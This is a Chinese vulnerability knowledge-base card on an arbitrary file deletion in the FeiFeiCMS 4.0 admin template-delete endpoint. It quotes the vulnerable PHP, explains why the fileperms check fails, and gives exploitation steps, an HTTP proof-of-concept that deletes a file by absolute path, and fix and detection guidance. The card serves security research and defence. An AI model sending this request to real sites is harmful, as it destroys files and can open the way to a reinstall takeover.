---
id: web-php-feifeicms-admin-tpl-del-unlink-absolute-path
title: FeiFeiCMS 4.0 后台 TplAction del() 任意文件删除：$_GET[id] 经 str_replace 星号转点与 admin_ff_url_repalce 后直接 @unlink($id)，id 传绝对路径 /Users/.../123.txt 即可删任意文件（fileperms 尾三位判断形同虚设）
type: scenario
domain: web
path: web/php
technique: feifeicms-tpl-action-unlink-absolute-path
tags:
- php
- cms
- feifeicms
- file-delete
- unlink
- backend
- code-audit
affected_versions: FeiFeiCMS 4.0
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1380
  verified_at: '2026-12-18T21:53:16+08:00'
  notes: 已对照原文及图07/08核对：TplAction del 源码（admin_ff_url_repalce(str_replace('*','.',trim($_GET['id'])))、substr(sprintf('%o',fileperms($id)),-3) 判断、@unlink($id)）、id 传绝对路径 /Users/wq/Desktop/123.txt、响应'删除文件成功！'与终端文件消失均与原文/截图一致；fileperms 判断形同虚设的解释符合 PHP 语义；affected_versions=FeiFeiCMS 4.0 取自原文标题；无 CVE。
url: /docs/web/php/web-php-feifeicms-admin-tpl-del-unlink-absolute-path/
draft: false
kb_aliases:
- FeiFeiCMS 模板删除 任意文件删除
- FeiFeiCMS TplAction del
- admin-tpl-del 任意文件删除
- admin_ff_url_repalce
- FeiFeiCMS 绝对路径 unlink
---

## 一句话结论

FeiFeiCMS 4.0 后台 `Lib/Lib/Action/Admin/TplAction.class.php` 的 `del()` 把 `$_GET['id']` 经 `str_replace('*','.')` 和 `admin_ff_url_repalce()` 处理后直接交给 `@unlink($id)`，没有把路径限制在模板目录内；`id` 传绝对路径（原文 `/Users/wq/Desktop/123.txt`）即可删除任意文件。前置的 `fileperms` 权限检查对常规权限的文件不生效。

## 原理

- 漏洞代码（TplAction.class.php 约第 88 行）：
  ```php
  public function del(){
      $id = admin_ff_url_repalce(str_replace('*','.',trim($_GET['id'])));
      if (!substr(sprintf("%o",fileperms($id)),-3)){
          $this->error('无删除权限！');
      }
      @unlink($id);
      if (!empty($_SESSION['tpl_jumpurl'])) { ... } else { $this->assign("jumpUrl",'?s=Admin/Tpl/Show'); }
      $this->success('删除文件成功！');
  }
  ```
  `id` 原样来自 GET；`str_replace('*','.', ...)` 把 `*` 换成 `.`（原文 payload 里直接写 `.` 也可），`admin_ff_url_repalce()` 不做路径限制；随后 `@unlink($id)`，`$id` 可以是任意绝对路径。
- **fileperms 判断为什么拦不住**：`fileperms($id)` 返回权限整数（如 0100644），`sprintf("%o", …)` 转八进制字符串再取 `substr(…, -3)` 后三位，取反判断——常规文件尾三位（如 "644"、"755"）是非空非 "0" 字符串，为真，`!` 后为假 → 不报错，继续 unlink；只有取到假值（如文件不存在时 `fileperms` 返回 false → sprintf 得 "0" → substr 得 "0" → 假）才会走 `无删除权限`。也就是说该检查基本只是“文件存在性”的副作用判断，并非真正的权限控制。
- 删除成功后 `success('删除文件成功！')`，原文在终端 `ls` 确认文件消失。

## 触发条件

- FeiFeiCMS 4.0 后台管理员会话；`index.php?s=/admin-tpl-del` 路由可达。
- 目标文件存在（不存在时 fileperms 为 false 会报“无删除权限”），且 Web 进程对其有删除权限。
- id 为绝对路径（或相对路径配合 `../` 也可，原文直接用绝对路径）。

## 利用步骤

1. 准备一个测试文件（原文在 macOS 桌面创建 `~/Desktop/123.txt`）。
2. 构造请求：`http://localhost:8888/4.0.181010/index.php?s=/admin-tpl-del&id=/Users/wq/Desktop/123.txt`，带上后台 Cookie 发送。
3. 响应出现“删除文件成功！”，终端 `ls 123.txt` 报 `No such file or directory`，文件被删。

## PoC

```http
GET /4.0.181010/index.php?s=/admin-tpl-del&id=/Users/wq/Desktop/123.txt HTTP/1.1
Host: localhost:8888
Cookie: PHPSESSID=<admin>; ff_user=<...>
```

响应：`删除文件成功！`（原文 Burp 截图与终端确认）。

## 变体与关联

- 同 CMS 另一处任意文件删除（DataAction del/delall 拼接 `DATA_PATH._bak/` + 穿越，需先备份建目录）：`web-php-feifeicms-admin-data-del-bak-unlink-traversal`。
- 同类“后台 unlink 不过滤路径/绝对路径”卡：`web-php-luckmall-admin-file-delete-filepaths-traversal-unlink`、`web-php-phpwind902-appcenter-delfile-arbitrary-file-delete`、`web-php-tinyshop-admin-back-del-uninstall-widget-arbitrary-file-delete`、`web-php-beescms-admin-ajax-del-pic-traversal-unlink`。
- 变体：Windows 下用盘符绝对路径；删配置文件/install.lock 等通常可进一步放大危害（原文未演示）。

## 检测与防御

- 修复：`id` 只接受模板目录内的文件名，用 `basename` + `realpath` 前缀校验；不要把 `fileperms` 当作权限校验。
- 检测：请求 `id` 含绝对路径或 `..`；后台删除接口出现非模板目录的路径。
- 加固：后台接口加 CSRF token；限制 Web 进程对业务外文件的删除权限。
